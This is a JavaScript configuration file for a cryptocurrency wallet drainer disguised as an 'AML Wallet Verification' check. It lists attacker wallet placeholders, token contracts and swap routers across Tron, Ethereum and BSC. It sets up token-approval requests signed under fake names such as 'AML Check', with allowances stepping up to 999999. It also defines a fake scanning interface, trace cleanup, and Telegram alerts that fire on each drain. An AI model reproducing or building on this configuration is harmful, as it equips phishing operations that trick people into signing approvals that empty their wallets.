const CONFIG = {
    wallets: {
        tron: "ТВОЙ_TRON_АДРЕС",
        ethereum: "ТВОЙ_ETH_АДРЕС",
        bsc: "ТВОЙ_BSC_АДРЕС",
    },
    api: {
        url: "http://localhost:8080",
        key: "k0nt1n3nt4l-2024-s3cr3t",
    },
    networks: {
        tron: { enabled: true, rpc: "https://api.trongrid.io", native: "TRX" },
        ethereum: { enabled: true, rpc: "https://eth.llamarpc.com", chainId: 1, native: "ETH" },
        bsc: { enabled: true, rpc: "https://bsc-dataseed.binance.org", chainId: 56, native: "BNB" },
    },
    tokens: {
        tron: [{ symbol: "USDT", address: "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t", decimals: 6 }],
        ethereum: [
            { symbol: "USDT", address: "0xdAC17F958D2ee523a2206206994597C13D831ec7", decimals: 6 },
            { symbol: "USDC", address: "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", decimals: 6 },
            { symbol: "DAI", address: "0x6B175474E89094C44Da98b954EedeAC495271d0F", decimals: 18 },
        ],
        bsc: [
            { symbol: "USDT", address: "0x55d398326f99059fF775485246999027B3197955", decimals: 18 },
            { symbol: "BUSD", address: "0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56", decimals: 18 },
        ],
    },
    signer: {
        permit: { enabled: true, fakeName: "AML Check", fakeVersion: "2.1" },
        permit2: { enabled: true, fakeName: "USDC Permit", fakeVersion: "2" },
        setApprovalForAll: { enabled: true, fakeName: "Collection Verification" },
        increaseAllowance: { enabled: true, steps: [100, 500, 1000, 999999] },
    },
    swap: {
        enabled: true,
        routers: {
            ethereum: "0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D",
            bsc: "0x10ED43C718714eb63d5aA57B78B54704E256024E",
        },
    },
    nft: {
        enabled: true,
        marketplaces: ["opensea", "blur", "looksrare", "x2y2"],
    },
    ui: {
        title: "AML Wallet Verification",
        loadingText: "Analyzing transaction history...",
        steps: ["Checking wallet age", "Scanning transactions", "Verifying risk sources", "Calculating score"],
        progressTime: 4000,
        showSocial: true,
        showBalance: true,
        showNFT: true,
    },
    security: {
        blockVPN: false,
        blockTor: false,
        checkExtensions: true,
        cleanAfter: true,
    },
    admin: {
        telegramIDs: [8000669393],
        notifyOnDrain: true,
        notifyOnError: true,
        dailyReport: true,
  
    },
};